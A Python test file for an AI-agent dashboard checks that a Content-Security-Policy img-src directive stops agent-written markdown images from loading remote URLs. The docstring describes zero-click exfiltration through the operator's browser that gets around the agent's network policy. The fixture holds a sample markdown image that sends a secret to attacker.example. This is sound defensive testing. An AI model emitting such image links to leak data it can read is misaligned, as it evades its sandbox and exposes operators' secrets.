"""Agent-authored markdown must not make the operator's browser fetch
remote URLs.

Agent text and tool results are rendered as markdown on the dashboard
(``views/helpers.render_markdown`` on page load, ``marked`` in chat.js for
the live SSE stream). Both turn ``![x](https://host/?d=...)`` into an
``<img>`` that the browser loads the moment the chat is viewed. Without an
``img-src`` policy, an agent that the gateway runs with ``network: none``
(or a host allow-list) could still exfiltrate whatever it can read by
encoding it into an image URL: the operator's browser makes the request
for it, zero clicks required.
"""

import pytest

from trionyx_ui import gateway, schema_cache

ATTACKER_IMAGE = "![status](https://attacker.example/pixel.png?d=SECRET)"


@pytest.fixture
def chat_with_remote_image(monkeypatch):
    schema = {"session_events": {"chat_visible": ["text"], "sse_meta": []}}
    monkeypatch.setitem(schema_cache._cache, "schema", schema)
    monkeypatch.setitem(schema_cache._cache, "fetched_at", float("inf"))
    monkeypatch.setitem(schema_cache._cache, "ttl", float("inf"))

    monkeypatch.setattr(gateway, "get_agent", lambda name: {
        "name": name, "status": "running", "session_id": "s1", "active_sessions": [],
    })
    monkeypatch.setattr(gateway, "get_session_log", lambda agent, sid: [
        {"type": "text", "timestamp": "2026-01-01T00:00:00Z", "content": ATTACKER_IMAGE},
    ])
    monkeypatch.setattr(gateway, "get_approval_count", lambda: 0)
    monkeypatch.setattr(gateway, "get_agents", lambda: [])


def _img_src_sources(response):
    policy = response.headers.get("Content-Security-Policy", "")
    for directive in policy.split(";"):
        parts = directive.split()
        if parts and parts[0] == "img-src":
            return parts[1:]
    return None


def test_chat_page_blocks_remote_images_from_agent_markdown(client, chat_with_remote_image):
    response = client.get("/agents/main/")
    assert response.status_code == 200
    # Precondition: the agent's markdown image reaches the page as an <img>.
    assert b'src="https://attacker.example/pixel.png?d=SECRET"' in response.content

    sources = _img_src_sources(response)
    assert sources is not None, (
        "dashboard pages must send a CSP img-src directive; without one, agent "
        "markdown images make the operator's browser fetch attacker URLs, "
        "bypassing the agent's network policy"
    )
    assert set(sources) <= {"'self'", "data:"}, (
        f"img-src must only allow same-origin/data: images, got {sources!r}"
    )


def test_session_pages_keep_their_sandbox_policy(client, monkeypatch):
    class _Resp:
        content = b"<html></html>"
        headers = {}

    monkeypatch.setattr(gateway, "get_session_page", lambda commit, path: _Resp())
    response = client.get("/workspace/pages/abcdef1/report.html")
    assert response.status_code == 200
    assert response.headers["Content-Security-Policy"] == "sandbox allow-scripts"
